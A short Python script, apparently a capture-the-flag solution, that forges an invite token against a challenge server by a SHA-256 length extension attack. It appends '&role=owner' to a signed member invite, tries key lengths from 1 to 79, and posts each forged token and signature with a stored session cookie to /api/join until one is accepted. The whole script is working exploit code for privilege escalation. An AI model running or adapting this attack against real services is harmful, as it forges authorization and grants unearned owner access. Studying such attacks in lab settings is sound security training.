import base64, json, urllib.request, sys
sys.path.insert(0,'.')
from sha256ext import extend

B="http://e33efbdb4da484bbf5569e78a1bbb569.playat.flagyard.com"
COOKIE=open('cookies.txt').read()
sid=[l.split()[-1] for l in COOKIE.splitlines() if 'sid' in l][0]

data=b'team=main&email=rz1@test.local&role=member'
sig="92de4487eb219f3d9dbfc206435d72890478ddb85cca5d94b3674294d777af5c"
app=b'&role=owner'

def post(path, obj):
    req=urllib.request.Request(B+path, data=json.dumps(obj).encode(),
        headers={'Content-Type':'application/json','Cookie':'sid='+sid})
    try:
        r=urllib.request.urlopen(req, timeout=20)
        return r.status, r.read().decode()
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode()

for L in range(1,80):
    ns, nd = extend(sig, data, app, L)
    tok=base64.b64encode(nd).decode()
    st, body = post('/api/join', {'token':tok,'sig':ns})
    if 'invalid invite signature' not in body:
        print("LEN",L,st,body)
        print("TOKEN",tok)
        break
    else:
        print(L, end=' ', flush=True)
